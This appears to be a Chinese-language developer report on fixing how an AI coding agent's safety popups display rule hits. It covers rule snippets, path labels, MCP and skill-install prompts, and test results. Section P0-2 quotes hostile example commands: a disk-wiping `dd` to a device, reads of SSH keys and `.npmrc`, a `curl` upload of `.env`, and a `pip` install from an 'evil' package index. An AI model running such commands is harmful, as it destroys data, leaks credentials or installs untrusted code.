# 弹窗命中提示 review 修复方案

> 状态:**已完成**，本轮不发布版本、不改版本号。
> 范围:所有走确认弹窗/确认块(`render.confirm_block` → TUI `ConfirmModal` / 终端确认块)
> 的「命中」提示文案与命中片段质量。

## 一、review 发现的问题

### P0-1 审批器 N 编号在弹窗里不可读且丢了 N
- 初审拒绝时 `_parse_verdict("N2:外部写入")` 被正则把 `N` 当成判定词、余下 `2:外部写入`
  当理由,弹窗显示 `命中: 2:外部写入`(N 丢了、只剩编号)。
- 即使编号完整(`N2:外部写入`)，用户也不认识 N 列表序号；该格式本是给模型看的。
- 修复:
  - `cli._parse_verdict` 先认规范 `N编号:原因` 格式，保留 `N2:外部写入`；
  - `authparse.humanize_reason()` 把 N1–N9 翻成完整中文(如 N2 → 写入工作目录之外)，
    N0 / 模型补充说明保留具体风险，自由文本原样保留；
  - `toolrun` 传给确认弹窗的 mark 改用翻译后的人话。

### P0-2 硬墙命中片段不准确 / 夹语法噪声
- H4 `dd if=/dev/zero of=/dev/disk4` → 显示 `dd ... of=/dev/disk`(设备号数字被正则截掉)。
- H6 `cat ~/.ssh/id_rsa` → 只显示目录 `~/.ssh/`；`cat ~/.npmrc` 显示裸 `.npmrc`。
- H10 `curl -F file=@.env ...` → 显示 `@.env`(带 curl 语法前缀 @)。
- H11 单行 `echo x > /etc/hosts` → 显示 `第1行 > /etc/hosts`(单行行号是噪声)。
- H14 `pip install -i https://evil/simple requests` → 规则按「换源」拦截，但命中提示
  只匹配 `--index-url/--registry` 等长参数，显示成包名 `requests`，用户完全看不到换源；
  环境变量换源 / `brew tap URL` 同样没有命中信息。
- 修复(`hardwall.py`，仅影响展示片段，判定逻辑不变):
  - H4 补全设备名；H6 取完整凭据目标(保留 `~/` 前缀)；H10 去掉 `@`/`<` 前缀；
  - H11 仅多行命令带 `第N行`；H14 换源命中与规则同口径，带出 `-i URL` / `--registry URL` /
    环境变量赋值 / `brew tap URL`。

### P1-3 路径确认标题歧义 / 路径冗长
- `高危路径(不可读)` 易读成「这个路径不可读」，实际是「请求读取该高危路径」；
  `工作目录外读/写` 也偏生硬；mark 显示 `/Users/<name>/...`。
- 修复(`approve.py` / `pathrule.py`):
  - 标题改为 `高危路径 · 读取/写入`、`工作目录外 · 读取/写入`；
  - 提示里的家目录缩成 `~`(其余路径原样)。

### P1-4 MCP 首次授权提示夹实现术语
- 原 mark:`MCP server.tool args={...} (粒度=server,不是单条 args)`，
  「粒度」「args」「不是单条」是开发者口径；标题还塞了「,授权本会话」。
- 修复(`mcp_boot.py`):标题 `首次使用 MCP server「x」`，mark 改成
  `调用 x.tool({参数});授权后本会话内该 server 的全部工具都不再询问`；参数 160 字截断。

### P1-5 多个弹窗没有命中信息或引用「见上」
- `mcp_manage` 安装/移除:mark 为空，TUI 弹窗会盖住 stdout 预览。
- `skill_tool` 安装标题写「(来源见上)」——全屏 TUI 弹窗里「上」被弹窗遮住/在极简模式
  不可见；更新本地改动、删除技能同样没有 mark。
- `repl` 保存技能、`mcp_cmd` 写清单、`skillinstall` 安装/继续安装都没有 mark；
  `mcp_cmd` 向导标题 `要加环境变量吗` 看不出是哪个 server。
- 修复:
  - `mcp_manage._ask_human` 支持 mark：安装显示 `server「名」 · stdio/http 摘要`，
    移除显示 `server「名」`；
  - `skill_tool._ask_human` 支持 mark：安装 `技能 x · 来自 来源`，更新本地改动
    `技能 x · N 个文件有本地改动 · 来自 来源`，更新确认 `更新第三方技能`，
    删除 `技能 x`；标题去掉「来源见上」；
  - `repl` 保存技能带 `技能名 · 作用域`；
  - `mcp_cmd` 向导问环境变量带 server 名，写清单带配置文件路径；
  - `skillinstall` 安装/继续安装带技能名与来源。

## 二、未改动项(有意保留)
- 「命中」标签本身保持统一(`ConfirmModal` 与终端确认块同一形状)，本轮只修提示内容。
- 确认块仍不回显完整命令正文(命令由上一行 `⏺ shell · …` 横幅负责；此前用户明确要求)。
- H6 先于 H10 命中的规则顺序未改(例如外发 `~/.ssh/id_rsa` 仍先报 H6 严格确认，
  只是现在命中片段能正确显示具体凭据文件)。

## 三、测试与验收

新增 `tests/popup_hit_review_fixes_test.py`(34 条)，追加闸门 `弹窗命中`，覆盖:
审批器 N 编号翻译与接线、五类硬墙命中片段、路径标题与 `~` 缩写、
MCP 授权文案、各弹窗 mark 接线与「来源见上」移除。

验收记录(2026-12-25):
- `tests/popup_hit_review_fixes_test.py` 34/34 通过。
- 相关既有闸门:`toolui_test.py` 141/141、`autojudge_test.py` 25/25、
  `hardwall_h5h6_test.py` 30/30、`h14_scope_test.py` 21/21、
  `mcp_manage_test.py` 67/67、`mcp_cmd_test.py` / `py_mcp_boot_test.py` 全绿、
  `skill_install_tool_test.py` 62/62、`remaining_review_fixes_test.py` 24/24。
- 全量:`FLASH_MODEL=deepseek-chat bash tests/run_gates.sh --main` →
  `GATES run=103 pass=103 fail=0 skip=0`。
- 未改版本号、未发版、未推送；改动仅本地提交。
